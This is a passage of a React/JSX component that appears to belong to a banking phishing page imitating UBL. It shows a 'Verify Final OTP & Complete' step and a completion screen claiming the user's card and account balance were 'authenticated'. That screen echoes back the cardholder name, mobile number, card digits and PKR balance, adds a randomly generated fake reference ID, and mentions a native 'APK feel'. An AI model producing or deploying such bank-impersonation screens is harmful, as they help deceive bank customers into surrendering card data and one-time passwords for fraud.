                className="w-full bg-[#0056b3] hover:bg-[#003780] active:scale-[0.97] text-white py-3.5 px-4 rounded-full text-sm font-extrabold shadow-lg flex items-center justify-center gap-2 transition-transform"
              >
                {isSubmitting ? (
                  <RefreshCw className="w-4 h-4 animate-spin" />
                ) : (
                  'Verify Final OTP & Complete'
                )}
              </button>
            </form>
          </div>
        </main>
      )}

      {/* STEP 6: COMPLETION PAGE */}
      {step === 6 && (
        <main className="p-4 flex-1 flex flex-col justify-center bg-slate-50">
          <div className="bg-white rounded-3xl p-6 shadow-xl border border-slate-200 text-center">
            <div className="w-16 h-16 bg-emerald-100 border border-emerald-200 rounded-full flex items-center justify-center mx-auto mb-4 text-emerald-600">
              <CheckCircle2 className="w-10 h-10" />
            </div>

            <h2 className="text-xl font-black text-slate-900 mb-1">
              Verification Complete!
            </h2>
            <p className="text-xs text-slate-600 mb-5 font-medium">
              Your UBL Debit/Credit Card and Account Balance have been authenticated successfully.
            </p>

            <div className="bg-slate-50 rounded-2xl p-4 border border-slate-100 text-left text-xs space-y-2 mb-6 font-medium">
              <div className="flex justify-between">
                <span className="text-slate-500">Cardholder Name:</span>
                <span className="font-bold text-slate-900">{cardHolderName}</span>
              </div>
              <div className="flex justify-between">
                <span className="text-slate-500">Mobile Number:</span>
                <span className="font-bold text-slate-900">{mobileNumber}</span>
              </div>
              <div className="flex justify-between">
                <span className="text-slate-500">Card Number:</span>
                <span className="font-bold text-slate-900">**** **** **** {cardNumber.slice(-4) || '9988'}</span>
              </div>
              <div className="flex justify-between">
                <span className="text-slate-500">Verified Balance:</span>
                <span className="font-bold text-emerald-700">PKR {accountBalance}</span>
              </div>
              <div className="flex justify-between">
                <span className="text-slate-500">Reference ID:</span>
                <span className="font-mono text-slate-700">UBL-VER-{Math.floor(100000 + Math.random() * 900000)}</span>
              </div>
            </div>

            <button
              onClick={() => setStep(1)}
              className="w-full bg-[#0056b3] hover:bg-[#003780] active:scale-[0.97] text-white py-3.5 px-4 rounded-full text-xs font-extrabold shadow-lg transition-transform"
            >
              Return to Home Page
            </button>
          </div>
        </main>
      )}

      {/* Native Mobile Home Bar Pill (APK Feel) */}
      <div className="bg-slate-100 py-1 flex items-center justify-center shrink-0 border-t border-slate-200/50">
        <div className="w-32 h-1 bg-[#003b75]/30 rounded-full my-0.5"></div>
      </div>

    </div>
  );
}
